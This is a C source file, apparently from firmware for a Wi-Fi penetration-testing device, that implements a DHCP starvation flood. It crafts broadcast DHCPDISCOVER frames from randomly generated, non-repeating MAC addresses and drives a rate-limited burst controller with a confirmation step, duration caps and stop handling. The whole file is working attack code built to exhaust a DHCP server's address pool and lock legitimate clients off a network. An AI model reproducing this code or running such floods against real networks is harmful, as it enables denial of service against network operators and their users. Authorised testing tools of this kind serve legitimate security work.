/*
 * net_dhcp_flood.c — pure DHCPDISCOVER builder, MAC generator and bounded
 * starvation controller (net_dhcp_flood.h, TASKS.md AKN-0023, ADR-0072).
 * No ESP-IDF header, no clock, no radio call.
 */
#include "net_dhcp_flood.h"

#include <string.h>

#include "net_ip_udp.h"
#include "net_l2.h"

static void put_u16be(uint8_t *p, uint16_t v)
{
    p[0] = (uint8_t)((v >> 8) & 0xFFu);
    p[1] = (uint8_t)(v & 0xFFu);
}

static void put_u32be(uint8_t *p, uint32_t v)
{
    p[0] = (uint8_t)((v >> 24) & 0xFFu);
    p[1] = (uint8_t)((v >> 16) & 0xFFu);
    p[2] = (uint8_t)((v >> 8) & 0xFFu);
    p[3] = (uint8_t)(v & 0xFFu);
}

static bool opt_len_ok(const char *s, size_t *out_len)
{
    if (s == NULL) {
        *out_len = 0u;
        return true;
    }
    size_t n = strlen(s);
    if (n > 63u) {
        return false;
    }
    *out_len = n;
    return true;
}

size_t net_dhcp_build_discover(const net_dhcp_discover_t *d, uint8_t *out, size_t cap)
{
    if (d == NULL || out == NULL) {
        return 0u;
    }
    size_t hlen = 0u;
    size_t vlen = 0u;
    if (!opt_len_ok(d->hostname, &hlen) || !opt_len_ok(d->vendor, &vlen)) {
        return 0u;
    }
    size_t opt_len = 3u + 2u + 9u + 1u; /* 53 + 55 + end */
    if (hlen > 0u) {
        opt_len += 2u + hlen;
    }
    if (vlen > 0u) {
        opt_len += 2u + vlen;
    }
    if (d->requested_ip != 0u) {
        opt_len += 2u + 4u;
    }
    size_t total = NET_DHCP_FIXED_LEN + 4u + opt_len;
    if (total < NET_DHCP_MIN_LEN) {
        total = NET_DHCP_MIN_LEN;
    }
    if (total > NET_DHCP_MAX_MSG || cap < total) {
        return 0u;
    }
    memset(out, 0, total);
    out[0] = 1u; /* BOOTREQUEST */
    out[1] = 1u; /* Ethernet */
    out[2] = 6u; /* MAC length */
    out[3] = 0u; /* hops */
    put_u32be(&out[4], d->xid);
    put_u16be(&out[8], d->secs);
    put_u16be(&out[10], d->flags);
    /* ciaddr/yiaddr/siaddr/giaddr stay zero; chaddr at offset 28. */
    memcpy(&out[28], d->mac, 6u);
    /* magic cookie 63 82 53 63 at offset 236 */
    out[236] = 0x63u;
    out[237] = 0x82u;
    out[238] = 0x53u;
    out[239] = 0x63u;
    size_t o = 240u;
    out[o++] = 53u; /* DHCP message type */
    out[o++] = 1u;
    out[o++] = 1u; /* DHCPDISCOVER */
    out[o++] = 55u; /* parameter request list */
    out[o++] = 9u;
    static const uint8_t k_params[9] = {1u, 3u, 6u, 15u, 26u, 28u, 51u, 58u, 59u};
    memcpy(&out[o], k_params, sizeof k_params);
    o += sizeof k_params;
    if (hlen > 0u) {
        out[o++] = 12u; /* host name */
        out[o++] = (uint8_t)hlen;
        memcpy(&out[o], d->hostname, hlen);
        o += hlen;
    }
    if (vlen > 0u) {
        out[o++] = 60u; /* vendor class identifier */
        out[o++] = (uint8_t)vlen;
        memcpy(&out[o], d->vendor, vlen);
        o += vlen;
    }
    if (d->requested_ip != 0u) {
        out[o++] = 50u; /* requested IP address */
        out[o++] = 4u;
        put_u32be(&out[o], d->requested_ip);
        o += 4u;
    }
    out[o++] = 255u; /* end option */
    /* Remaining bytes up to `total` (at least 300) are zero padding. */
    return total;
}

size_t net_dhcp_build_frame(const uint8_t mac[6], uint32_t xid, uint16_t secs,
                            uint32_t requested_ip, const char *hostname, const char *vendor,
                            uint8_t *out, size_t cap)
{
    if (mac == NULL || out == NULL) {
        return 0u;
    }
    net_dhcp_discover_t d;
    memset(&d, 0, sizeof d);
    memcpy(d.mac, mac, 6u);
    d.xid = xid;
    d.secs = secs;
    d.flags = NET_DHCP_FLAG_BROADCAST;
    d.requested_ip = requested_ip;
    d.hostname = hostname;
    d.vendor = vendor;

    uint8_t disc[NET_DHCP_MAX_MSG];
    size_t dlen = net_dhcp_build_discover(&d, disc, sizeof disc);
    if (dlen == 0u) {
        return 0u;
    }
    uint8_t udp[NET_IPUDP_UDP_HDR_LEN + NET_DHCP_MAX_MSG];
    size_t ulen = net_ipudp_build(0u, 0xFFFFFFFFu, NET_DHCP_CLIENT_PORT, NET_DHCP_SERVER_PORT, disc,
                                dlen, udp, sizeof udp);
    if (ulen == 0u) {
        return 0u;
    }
    uint8_t ip[NET_IPUDP_IPV4_HDR_LEN + sizeof udp];
    size_t ilen = net_ipudp_ipv4_build(NET_IPUDP_PROTO_UDP, 0u, 0xFFFFFFFFu, 64u, (uint16_t)xid, udp,
                                 ulen, ip, sizeof ip);
    if (ilen == 0u) {
        return 0u;
    }
    static const uint8_t k_bcast[NET_L2_MAC_LEN] = {0xFFu, 0xFFu, 0xFFu, 0xFFu, 0xFFu, 0xFFu};
    return net_l2_build_data(false, false, k_bcast, mac, k_bcast, 0u, NET_L2_ETHERTYPE_IPV4, ip,
                             ilen, out, cap);
}

/* ---- MAC generator ----------------------------------------------------------------------- */

uint32_t net_dhcp_xorshift32(uint32_t *state)
{
    if (state == NULL) {
        return 0u;
    }
    uint32_t x = *state;
    if (x == 0u) {
        x = 0x9E3779B9u;
    }
    x ^= x << 13;
    x ^= x >> 17;
    x ^= x << 5;
    *state = x;
    return x;
}

void net_dhcp_macgen_init(net_dhcp_macgen_t *g, uint32_t seed)
{
    if (g == NULL) {
        return;
    }
    memset(g, 0, sizeof(*g));
    g->rng = seed != 0u ? seed : 0xA5A5F00Du;
}

static bool ring_contains(const net_dhcp_macgen_t *g, const uint8_t mac[6])
{
    for (size_t i = 0u; i < g->ring_count; i++) {
        if (memcmp(g->ring[i], mac, 6u) == 0) {
            return true;
        }
    }
    return false;
}

bool net_dhcp_macgen_next(net_dhcp_macgen_t *g, uint8_t mac[6])
{
    if (g == NULL || mac == NULL) {
        return false;
    }
    for (unsigned attempt = 0u; attempt < 128u; attempt++) {
        uint8_t candidate[6];
        for (size_t i = 0u; i < 6u; i++) {
            candidate[i] = (uint8_t)(net_dhcp_xorshift32(&g->rng) & 0xFFu);
        }
        candidate[0] = (uint8_t)((candidate[0] & 0xFEu) | 0x02u);
        if (ring_contains(g, candidate)) {
            continue;
        }
        memcpy(&g->ring[g->ring_pos][0], candidate, 6u);
        g->ring_pos = (g->ring_pos + 1u) % NET_DHCP_MAC_HISTORY;
        if (g->ring_count < NET_DHCP_MAC_HISTORY) {
            g->ring_count++;
        }
        memcpy(mac, candidate, 6u);
        g->generated++;
        return true;
    }
    return false;
}

/* ---- bounded flood controller ------------------------------------------------------------ */

static bool cfg_valid(const net_dhcp_cfg_t *cfg)
{
    if (cfg->channel < 1u || cfg->channel > 14u) {
        return false;
    }
    if (cfg->rate_pps < NET_DHCP_MIN_RATE_PPS || cfg->rate_pps > NET_DHCP_MAX_RATE_PPS) {
        return false;
    }
    if (cfg->burst_ms < NET_DHCP_MIN_BURST_MS || cfg->burst_ms > NET_DHCP_MAX_BURST_MS) {
        return false;
    }
    if (cfg->duration_ms < NET_DHCP_MIN_DURATION_MS || cfg->duration_ms > NET_DHCP_MAX_DURATION_MS) {
        return false;
    }
    return true;
}

void net_dhcp_ctrl_init(net_dhcp_ctrl_t *c)
{
    if (c != NULL) {
        memset(c, 0, sizeof(*c));
        c->state = NET_DHCP_STATE_IDLE;
        c->stop_reason = NET_DHCP_STOP_NONE;
    }
}

void net_dhcp_ctrl_reset(net_dhcp_ctrl_t *c)
{
    net_dhcp_ctrl_init(c);
}

akn_err_t net_dhcp_ctrl_confirm(net_dhcp_ctrl_t *c, const net_dhcp_cfg_t *cfg)
{
    if (c == NULL || cfg == NULL) {
        return AKN_ERR_INVALID_ARG;
    }
    if (c->state == NET_DHCP_STATE_CONFIRMED || c->state == NET_DHCP_STATE_RUNNING) {
        return AKN_ERR_STATE;
    }
    if (!cfg_valid(cfg)) {
        return AKN_ERR_INVALID_ARG;
    }
    memset(c, 0, sizeof(*c));
    c->cfg = *cfg;
    c->state = NET_DHCP_STATE_CONFIRMED;
    c->stop_reason = NET_DHCP_STOP_NONE;
    return AKN_OK;
}

akn_err_t net_dhcp_ctrl_start(net_dhcp_ctrl_t *c, uint64_t now_us)
{
    if (c == NULL) {
        return AKN_ERR_INVALID_ARG;
    }
    if (c->state != NET_DHCP_STATE_CONFIRMED) {
        return AKN_ERR_STATE;
    }
    c->state = NET_DHCP_STATE_RUNNING;
    c->stop_reason = NET_DHCP_STOP_NONE;
    c->started_us = now_us;
    c->next_burst_us = now_us;
    c->last_tick_us = now_us;
    c->burst_accum = 0u;
    c->bursts = 0u;
    c->sent = 0u;
    c->errors = 0u;
    c->unique_macs = 0u;
    c->elapsed_ms = 0u;
    c->remaining_ms = c->cfg.duration_ms;
    net_dhcp_macgen_init(&c->macgen, c->cfg.seed);
    return AKN_OK;
}

static void finish_with(net_dhcp_ctrl_t *c, uint64_t now_us, net_dhcp_stop_reason_t reason)
{
    uint64_t elapsed_us = now_us >= c->started_us ? now_us - c->started_us : 0u;
    uint64_t duration_us = (uint64_t)c->cfg.duration_ms * 1000u;
    if (elapsed_us > duration_us) {
        elapsed_us = duration_us;
    }
    c->elapsed_ms = (uint32_t)(elapsed_us / 1000u);
    c->remaining_ms = c->cfg.duration_ms - c->elapsed_ms;
    c->last_tick_us = now_us;
    c->stop_reason = reason;
    c->state = NET_DHCP_STATE_STOPPED;
}

static akn_err_t emit_burst(net_dhcp_ctrl_t *c, net_dhcp_tx_fn tx, void *ctx)
{
    uint32_t add = (uint32_t)c->cfg.rate_pps * (uint32_t)c->cfg.burst_ms;
    c->burst_accum += add;
    uint32_t count = c->burst_accum / 1000u;
    c->burst_accum %= 1000u;
    for (uint32_t i = 0u; i < count; i++) {
        uint8_t mac[6];
        if (!net_dhcp_macgen_next(&c->macgen, mac)) {
            c->errors++;
            return AKN_ERR_NO_MEM;
        }
        uint32_t xid = net_dhcp_xorshift32(&c->macgen.rng);
        if (xid == 0u) {
            xid = 1u;
        }
        uint8_t frame[NET_DHCP_FRAME_MAX];
        size_t n = net_dhcp_build_frame(mac, xid, 0u, 0u, NULL, NULL, frame, sizeof frame);
        if (n == 0u) {
            c->errors++;
            return AKN_ERR_INVALID_ARG;
        }
        akn_err_t err = tx(ctx, frame, n);
        if (err != AKN_OK) {
            c->errors++;
            return err;
        }
        c->sent++;
        c->unique_macs = c->macgen.generated;
    }
    c->bursts++;
    return AKN_OK;
}

akn_err_t net_dhcp_ctrl_tick(net_dhcp_ctrl_t *c, uint64_t now_us, net_dhcp_tx_fn tx, void *ctx)
{
    if (c == NULL || tx == NULL) {
        return AKN_ERR_INVALID_ARG;
    }
    if (c->state != NET_DHCP_STATE_RUNNING) {
        return AKN_ERR_STATE;
    }
    if (now_us < c->started_us) {
        return AKN_ERR_INVALID_ARG;
    }
    uint64_t elapsed_us = now_us - c->started_us;
    uint64_t duration_us = (uint64_t)c->cfg.duration_ms * 1000u;
    if (elapsed_us >= duration_us) {
        bool stalled = elapsed_us > duration_us + (uint64_t)NET_DHCP_TIMEOUT_GRACE_MS * 1000u;
        finish_with(c, now_us, stalled ? NET_DHCP_STOP_TIMEOUT : NET_DHCP_STOP_DONE);
        return AKN_OK;
    }
    c->last_tick_us = now_us;
    c->elapsed_ms = (uint32_t)(elapsed_us / 1000u);
    c->remaining_ms = (uint32_t)((duration_us - elapsed_us) / 1000u);

    uint32_t done = 0u;
    while (now_us >= c->next_burst_us && done < NET_DHCP_MAX_CATCHUP_BURSTS) {
        akn_err_t err = emit_burst(c, tx, ctx);
        if (err != AKN_OK) {
            finish_with(c, now_us, NET_DHCP_STOP_ERROR);
            return err;
        }
        c->next_burst_us += (uint64_t)c->cfg.burst_ms * 1000u;
        done++;
    }
    if (c->next_burst_us <= now_us) {
        c->next_burst_us = now_us + (uint64_t)c->cfg.burst_ms * 1000u; /* bounded catch-up */
    }
    return AKN_OK;
}

bool net_dhcp_ctrl_stop(net_dhcp_ctrl_t *c, uint64_t now_us, net_dhcp_stop_reason_t reason)
{
    if (c == NULL) {
        return false;
    }
    if (c->state == NET_DHCP_STATE_CONFIRMED) {
        c->state = NET_DHCP_STATE_IDLE;
        c->stop_reason = NET_DHCP_STOP_NONE;
        return true;
    }
    if (c->state != NET_DHCP_STATE_RUNNING) {
        return false;
    }
    if (reason == NET_DHCP_STOP_NONE) {
        reason = NET_DHCP_STOP_USER;
    }
    finish_with(c, now_us, reason);
    return true;
}

bool net_dhcp_ctrl_stop_user(net_dhcp_ctrl_t *c, uint64_t now_us)
{
    return net_dhcp_ctrl_stop(c, now_us, NET_DHCP_STOP_USER);
}

const char *net_dhcp_state_str(net_dhcp_state_t state)
{
    switch (state) {
        case NET_DHCP_STATE_IDLE:
            return "idle";
        case NET_DHCP_STATE_CONFIRMED:
            return "confirmed";
        case NET_DHCP_STATE_RUNNING:
            return "running";
        case NET_DHCP_STATE_STOPPED:
            return "stopped";
    }
    return "?";
}

const char *net_dhcp_stop_reason_str(net_dhcp_stop_reason_t reason)
{
    switch (reason) {
        case NET_DHCP_STOP_NONE:
            return "none";
        case NET_DHCP_STOP_DONE:
            return "done";
        case NET_DHCP_STOP_USER:
            return "user";
        case NET_DHCP_STOP_ERROR:
            return "error";
        case NET_DHCP_STOP_TIMEOUT:
            return "timeout";
    }
    return "?";
}
